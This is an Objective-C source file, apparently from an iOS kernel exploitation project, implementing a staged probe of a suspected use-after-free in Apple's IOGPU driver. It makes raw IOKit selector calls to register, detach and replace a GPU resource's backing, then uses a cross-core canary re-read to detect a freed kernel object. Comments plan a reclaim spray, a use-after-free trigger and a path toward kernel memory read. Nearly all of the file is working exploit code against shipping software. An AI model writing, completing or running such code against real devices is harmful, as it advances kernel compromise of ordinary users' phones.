//
//  P191IogpuStaleMapping.m — the IOGPU stale-mapping ladder (note 296 §18).
//
//  Kernel side proven statically on 24C65 (IOGPUFamily carve):
//    sel 0x24 = IOGPUResourceCreateIOSurface
//    sel 0x25 = IOGPUResource::detach_backing
//    sel 0x26 = IOGPUResource::replace_backing_bytes(task, addr, len)
//    sel 0x27 = IOGPUResource::replace_backing_ranges(task, addr, count, flags,
//               out) — kernel copies count*0x10 {addr,len} descriptors from OUR
//               address space, installs the new backing, and RELEASES THE OLD
//               BACKING at resource+0x90 with no live-mapping guard.
//  Userland side: exported wrappers (IOGPUResourceReplaceBacking*) and
//  IOGPUDeviceCreate / IOGPUDeviceGetConnect — no entitlement anywhere.
//
//  The v1 ladder (budget law: one risky call per arm, logs fsync'd BEFORE each):
//    L0  surface create (own IOSurface) + IOGPU conn            — panic-free
//    L1  sel 0x24 register the surface as a GPU resource        — panic-free
//    L2  sel 0x25 detach_backing FIRST — the inner replace worker
//        refuses "Not detached" unless resource+0x30 bit4 is set — ARMED
//    L3  sel 0x27 bit1=0 with a size-MATCHED range set: the kernel
//        builds the new descriptor from OUR ranges, requires
//        size == old backing size, then releases the old backing
//        at +0x90 and clears +0x88 unwalked. A client map of the
//        old backing (if made via the bit1=1 path or makeMapping)
//        then references the released object                   — ARMED
//    L4  guarded re-read of any mapping + a second sel 0x27 as the
//        use-after-free trigger (the canary oracle)            — ARMED
//  v1 did NOT spray. The re-read after L3/L4 is the oracle: unchanged content
//  = the pager refs kept the pages; foreign/truncated = stale mapping.
//
//  NEVER sets hasKread. hasKread stays gated on kread32(kbase)==0xfeedfacf.
//

#import "P191IogpuStaleMapping.h"
#import "LabDeviceProfile.h"
#import "LabLocalTime.h"

#import <Foundation/Foundation.h>
#import <dlfcn.h>
#import <fcntl.h>
#import <mach/mach.h>
#import <mach/vm_map.h>
#import <signal.h>
#import <setjmp.h>
#import <string.h>
#import <unistd.h>
#import <CoreFoundation/CoreFoundation.h>

#define P191_BUILD @"p191-iogpu-stalemap-v1"

/* per-core oracle result (file scope: __block arrays of local types don't compile) */
struct p191_core { volatile uint32_t v0, vN; int st; };

/* IOSurface in the dlsym world: the type is NOT declared in the iOS SDK
   (private framework — the macOS syntax check masked this, CI caught it) */
typedef struct __IOSurface *IOSurfaceRef;
typedef struct __IOSurface *(*IOSurfCreate_t)(CFDictionaryRef);
typedef uint32_t (*IOSurfGetID_t)(IOSurfaceRef);
typedef void *(*IOSurfBase_t)(IOSurfaceRef, uint32_t, void **);
typedef void *(*IOSurfLock_t)(IOSurfaceRef, uint32_t);
typedef mach_port_t io_service_t;   /* IOKit headers are macOS-only (AGENTS.md law) */

/* thread affinity comes from the public mach/thread_policy.h — no local decls */

/* guarded fault plumbing */
static sigjmp_buf p191_jmp;
static volatile int p191_in = 0;
static void p191_fault(int sig) {
    if (p191_in) { p191_in = 0; siglongjmp(p191_jmp, sig); }
    signal(sig, SIG_DFL); raise(sig);
}
static void p191_guards(void) {
    signal(SIGTRAP, p191_fault); signal(SIGSEGV, p191_fault);
    signal(SIGBUS, p191_fault);  signal(SIGILL, p191_fault);
}

@implementation P191IogpuStaleMapping

+ (NSString *)tap {
    NSMutableString *log = [NSMutableString string];
    NSString *docs = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSString *logPath = [docs stringByAppendingPathComponent:@"p191_iogpu_stalemap_log.txt"];
    int lfd = open(logPath.UTF8String, O_CREAT | O_WRONLY | O_TRUNC, 0644);
    void (^L)(NSString *) = ^(NSString *s) {
        [log appendString:s]; [log appendString:@"\n"];
        if (lfd >= 0) { const char *c = s.UTF8String; write(lfd, c, strlen(c)); write(lfd, "\n", 1); }
    };
    void (^SYNC)(void) = ^(void) {
        if (lfd >= 0) { fcntl(lfd, F_FULLFSYNC); }
    };
    p191_guards();

    L([NSString stringWithFormat:@"=== %@ ===", P191_BUILD]);
    L([NSString stringWithFormat:@"time %@   machine %@   os %@",
       LabLocalMilitaryNow() ?: @"?", [LabDeviceProfile machine] ?: @"?",
       [LabDeviceProfile osversion] ?: @"?"]);
    L(@"law: sel 0x24 create / 0x25 detach / 0x26 bytes / 0x27 ranges; old backing "
      @"released with no live-mapping guard (note 296 §18). v1 = oracle only, NO spray.");

    /* ---- dlsym the IOGPU framework (P010 pattern) ---- */
    void *iogpu = dlopen("/System/Library/PrivateFrameworks/IOGPU.framework/IOGPU",
                         RTLD_NOW | RTLD_LAZY);
    if (!iogpu) iogpu = dlopen("/System/Library/Frameworks/IOGPU.framework/IOGPU",
                               RTLD_NOW | RTLD_LAZY);
    if (!iogpu) { L(@"STOP: IOGPU framework not loadable"); if (lfd>=0){fcntl(lfd,F_FULLFSYNC);close(lfd);} return log; }

    void *(*devCreate)(void *) = (void *(*)(void *))dlsym(iogpu, "IOGPUDeviceCreate");
    mach_port_t (*devConn)(void *) = (mach_port_t (*)(void *))dlsym(iogpu, "IOGPUDeviceGetConnect");
    void (*devRelease)(void *) = (void (*)(void *))dlsym(iogpu, "IOGPUDeviceRelease");
    /* exported resource APIs — the wrappers carry the exact ABI */
    void *(*resCreateIOSurface)(void *, void *, void *) =
        (void *(*)(void *, void *, void *))dlsym(iogpu, "IOGPUResourceCreateIOSurface");
    long (*resReplaceBytes)(void *, void *, void *) =
        (long (*)(void *, void *, void *))dlsym(iogpu, "IOGPUResourceReplaceBackingWithBytes");
    long (*resReplaceRanges)(void *, void *, void *, long, void *) =
        (long (*)(void *, void *, void *, long, void *))dlsym(iogpu, "IOGPUResourceReplaceBackingWithRanges");
    if (!devCreate || !devConn) { L(@"STOP: IOGPUDeviceCreate symbols missing"); if (lfd>=0){fcntl(lfd,F_FULLFSYNC);close(lfd);} return log; }

    /* ---- L0: our own IOSurface + conn ---- */
    L(@"");
    L(@"--- L0: surface + conn ---");
    SYNC();
    /* IOSurface property keys — dlsym world, no headers (AGENTS.md law) */
    NSDictionary *props = @{
        @"IOSurfaceAllocSize": @(0x4000),
        @"IOSurfaceWidth": @64,
        @"IOSurfaceHeight": @64,
        @"IOSurfaceBytesPerRow": @256,
        @"IOSurfaceBytesPerElement": @1,
        @"IOSurfaceIsGlobal": @(YES),
    };
    IOSurfaceRef surf = NULL;
    IOSurfCreate_t surfCreate = (IOSurfCreate_t)dlsym(RTLD_DEFAULT, "IOSurfaceCreate");
    IOSurfGetID_t surfID = (IOSurfGetID_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetID");
    if (!surfCreate || !surfID) {
        void *iof = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_NOW);
        if (iof) {
            surfCreate = (IOSurfCreate_t)dlsym(iof, "IOSurfaceCreate");
            surfID = (IOSurfGetID_t)dlsym(iof, "IOSurfaceGetID");
        }
    }
    if (surfCreate) surf = surfCreate((__bridge CFDictionaryRef)props);
    if (!surf) { L(@"STOP: IOSurfaceCreate failed"); if (lfd>=0){fcntl(lfd,F_FULLFSYNC);close(lfd);} return log; }
    uint32_t sid = surfID(surf);
    L([NSString stringWithFormat:@"surface=%p id=0x%x size=0x4000 (global, our pages)", surf, sid]);

    io_service_t svc = 0;
    mach_port_t conn = 0;
    {
        void *iokit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_NOW);
        CFDictionaryRef (*pMatch)(const char *) =
            (CFDictionaryRef (*)(const char *))dlsym(iokit, "IOServiceMatching");
        io_service_t (*pGet)(mach_port_t, CFDictionaryRef) =
            (io_service_t (*)(mach_port_t, CFDictionaryRef))dlsym(iokit, "IOServiceGetMatchingService");
        kern_return_t (*pRel)(io_service_t) =
            (kern_return_t (*)(io_service_t))dlsym(iokit, "IOObjectRelease");
        mach_port_t *pMain = (mach_port_t *)dlsym(iokit, "kIOMainPortDefault");
        if (!pMain) pMain = (mach_port_t *)dlsym(iokit, "kIOMasterPortDefault");
        svc = pGet(*pMain, pMatch("IOGPU"));   /* C string, not CFSTR (p010/p065 law) */
        L([NSString stringWithFormat:@"IOGPU service=%u", svc]);
        void *dev = devCreate((void *)(uintptr_t)svc);
        L([NSString stringWithFormat:@"IOGPUDeviceCreate -> %p", dev]);
        if (!dev) { L(@"STOP: device create failed"); if (lfd>=0){fcntl(lfd,F_FULLFSYNC);close(lfd);} return log; }
        conn = devConn(dev);
        L([NSString stringWithFormat:@"IOGPUDeviceGetConnect -> %u", conn]);
        if (devRelease && svc) pRel(svc);
    }
    if (!conn) { L(@"STOP: no connect"); if (lfd>=0){fcntl(lfd,F_FULLFSYNC);close(lfd);} return log; }

    /* raw selector calls (struct method ABI from the userland wrappers) */
    kern_return_t (*callStruct)(mach_port_t, uint32_t, const void *, size_t,
                                void *, size_t *) =
        (kern_return_t (*)(mach_port_t, uint32_t, const void *, size_t, void *, size_t *))
        dlsym(dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_NOW),
              "IOConnectCallStructMethod");
    if (!callStruct) { L(@"STOP: IOConnectCallStructMethod missing"); if (lfd>=0){fcntl(lfd,F_FULLFSYNC);close(lfd);} return log; }

    /* ---- L1: sel 0x24 register the surface as a GPU resource ---- */
    L(@"");
    L(@"--- L1: sel 0x24 create-resource-from-surface ---");
    SYNC();
    /* wrapper ABI (disasm): in = {u32 ?@0, u32 1@4, u64 0@8, u64 devfield@0x10,
       u64 x1@0x18, u64 x2@0x20}; we mirror it with our surface id in x1 slot */
    /* the wrapper disasm spans 0x28: {u32@0, u32 1@4, u64 0@8, u64 dev@0x10,
       u64 x1@0x18 (surface id), u64 x2@0x20}. The earlier 0x18 array both
       overflowed (stack-guard abort 17:25:51) and got the size check 0xe00002c2 */
    uint8_t in24[0x28]; memset(in24, 0, sizeof in24);
    *(uint32_t *)(in24 + 4) = 1;
    *(uint64_t *)(in24 + 0x18) = sid;   /* x1 slot = surface id */
    uint8_t out8[8]; memset(out8, 0, sizeof out8);
    size_t osz = sizeof out8;
    kern_return_t kr1 = callStruct(conn, 0x24, in24, sizeof in24, out8, &osz);
    uint32_t rid = *(uint32_t *)out8;
    L([NSString stringWithFormat:@"sel24 kr=0x%x out(id?)=0x%x sz=%zu", kr1, rid, osz]);
    if (kr1 != 0) {
        L(@"L1 failed — the 24C65 sel-0x24 ABI needs the device-object path; "
          @"the raw-call shape is recorded for v2 (resource object via IOGPUResourceCreateIOSurface)");
        CFRelease(surf);
        if (lfd>=0){fcntl(lfd,F_FULLFSYNC);close(lfd);} return log;
    }

    /* ---- L2 (ARMED): sel 0x25 detach — sets the detached flag the replace
       worker requires ("Not detached" otherwise, 24C65 law) ---- */
    L(@"");
    L(@"--- L2: sel 0x25 detach (sets resource+0x30 bit4) — ARMED ---");
    NSString *arm = [docs stringByAppendingPathComponent:@"p191_arm.txt"];
    if (![[NSFileManager defaultManager] fileExistsAtPath:arm]) {
        L(@"not armed (Documents/p191_arm.txt absent) — ladder ends clean after L1");
        L(@"VERDICT: resource plumbing recorded; arm to run detach+replace");
        CFRelease(surf);
        if (lfd>=0){fcntl(lfd,F_FULLFSYNC);close(lfd);} return log;
    }
    [[NSFileManager defaultManager] removeItemAtPath:arm error:nil];  /* consumed */
    SYNC();
    kern_return_t kr2 = 0;
    {
        kern_return_t (*callScalar)(mach_port_t, uint32_t, const uint64_t *, uint32_t,
                                    void *, size_t *, void *, size_t *, void *, size_t *) =
            (kern_return_t (*)(mach_port_t, uint32_t, const uint64_t *, uint32_t,
                               void *, size_t *, void *, size_t *, void *, size_t *))
            dlsym(dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_NOW),
                  "IOConnectCallScalarMethod");
        uint64_t in25[1]; in25[0] = rid;
        if (sigsetjmp(p191_jmp, 1) == 0) {
            p191_in = 1;
            kr2 = callScalar ? callScalar(conn, 0x25, in25, 1, NULL, NULL, NULL, NULL, NULL, NULL) : -2;
            p191_in = 0;
        } else { p191_in = 0; kr2 = -1; }
    }
    L([NSString stringWithFormat:@"sel25 detach kr=0x%x", kr2]);

    /* ---- L3 (same arm): sel 0x27 with a size-MATCHED range set — the release
       oracle. Worker law: new descriptor size must equal the old backing size,
       else "Size mismatch" (0xe00002c2 — itself a receipt). ---- */
    L(@"");
    L(@"--- L3: sel 0x27 ranges bit1=0, size 0x4000 — the release oracle ---");
    SYNC();
    void *base = NULL;
    {
        IOSurfBase_t sBase = (IOSurfBase_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetBaseAddressUseVM");
        if (sBase) base = sBase(surf, 0, NULL);
        if (!base) {
            IOSurfLock_t sLock = (IOSurfLock_t)dlsym(RTLD_DEFAULT, "IOSurfaceLock");
            if (sLock) base = sLock(surf, 1);
        }
    }
    L([NSString stringWithFormat:@"surface cpu base=%p (our range source)", base]);
    /* canary fill BEFORE the replace */
    if (base) {
        volatile uint32_t *w = (volatile uint32_t *)base;
        for (int i = 0; i < 0x4000/4; i++) w[i] = 0xC0DEC0DEu ^ (uint32_t)i;
    }
    uint8_t ranges[0x10]; memset(ranges, 0, sizeof ranges);
    *(uint64_t *)(ranges + 0) = (uint64_t)(uintptr_t)base;
    *(uint64_t *)(ranges + 8) = 0x4000;
    uint8_t in27[0x18]; memset(in27, 0, sizeof in27);
    *(uint32_t *)(in27 + 0) = rid;
    *(uint8_t *)(in27 + 4) = 0x00;              /* bit1=0: plain release path */
    *(uint64_t *)(in27 + 8) = (uint64_t)(uintptr_t)ranges;
    *(uint64_t *)(in27 + 16) = 1;               /* count=1 */
    kern_return_t kr3 = 0;
    if (sigsetjmp(p191_jmp, 1) == 0) {
        p191_in = 1;
        uint64_t o3 = 0; size_t o3s = 8;
        kr3 = callStruct(conn, 0x27, in27, sizeof in27, &o3, &o3s);
        p191_in = 0;
    } else { p191_in = 0; kr3 = -1; }
    L([NSString stringWithFormat:@"sel27 replace kr=0x%x (0xe00002c2=size mismatch, "
      @"0=installed+released)", kr3]);

    /* ---- L4: the oracle — guarded canary re-read, CROSS-CORE ----
       27.x TLB flushes are unreliable (kfd physrw_pte in-source note + the
       QAIC writeup): a single core's re-read can show a stale view. Read
       from three threads pinned to distinct cores via thread affinity. */
    SYNC();
    if (base) {
        kern_return_t (*tPolicy)(thread_act_t, thread_policy_flavor_t,
                                 thread_policy_t, mach_msg_type_number_t) =
            (kern_return_t (*)(thread_act_t, thread_policy_flavor_t,
                               thread_policy_t, mach_msg_type_number_t))
            dlsym(dlopen("/System/Library/Frameworks/System.framework/Versions/B/System", RTLD_NOW),
                  "thread_policy_set");
        if (!tPolicy) tPolicy = (kern_return_t (*)(thread_act_t, thread_policy_flavor_t,
                               thread_policy_t, mach_msg_type_number_t))
            dlsym(RTLD_DEFAULT, "thread_policy_set");
        uint32_t e0 = 0xC0DEC0DEu, eN = 0xC0DEC0DEu ^ 0xFFF;
        __block int intact = 0, changed = 0, trapped = 0;
        struct p191_core *p191_res = (struct p191_core *)calloc(3, sizeof(struct p191_core));
        dispatch_apply(3, dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0),
                       ^(size_t idx) {
            thread_act_t self = mach_thread_self();
            if (tPolicy) {
                thread_affinity_policy_data_t ap;
                memset(&ap, 0, sizeof ap);
                ap.affinity_tag = (integer_t)idx;
                tPolicy(self, THREAD_AFFINITY_POLICY, (thread_policy_t)&ap,
                        THREAD_AFFINITY_POLICY_COUNT);
            }
            volatile uint32_t *r = (volatile uint32_t *)base;
            struct p191_core *out = &p191_res[idx];
            if (sigsetjmp(p191_jmp, 1) == 0) {
                p191_in = 1;
                out->v0 = r[0]; out->vN = r[0x4000/4 - 1];
                p191_in = 0; out->st = 0;
            } else { p191_in = 0; out->st = 1; }
        });
        for (int i = 0; i < 3; i++) {
            if (p191_res[i].st) { trapped++; continue; }
            if (p191_res[i].v0 == e0 && p191_res[i].vN == eN) intact++;
            else changed++;
            L([NSString stringWithFormat:@"core %d re-read: 0x%08x/0x%08x", i,
               p191_res[i].v0, p191_res[i].vN]);
        }
        L([NSString stringWithFormat:@"oracle: intact=%d changed=%d trapped=%d "
          @"(intact on ALL cores = no free visible; ANY changed core = stale mapping; "
          @"mixed = TLB inconsistency — re-read is mandatory law on 27.x)",
          intact, changed, trapped]);
        free(p191_res);
    }
    L(@"L4 note: freed object = the kernel-side backing descriptor at +0x90 "
      @"(released, +0x88 cleared unwalked). v2 adds the reclaim spray after a "
      @"confirmed free signal and a second sel-0x27 as the use-after-free trigger.");

    /* ---- verdict ---- */
    L(@"");
    L(@"--- VERDICT ---");
    L(@"hasKread stays NO — the gate remains kread32(kbase)==0xfeedfacf.");
    L(@"Occupancy/UAF-class receipts only. No spray this run. One risky ladder per arm.");
    CFRelease(surf);
    SYNC();
    if (lfd >= 0) close(lfd);
    return log;
}

@end
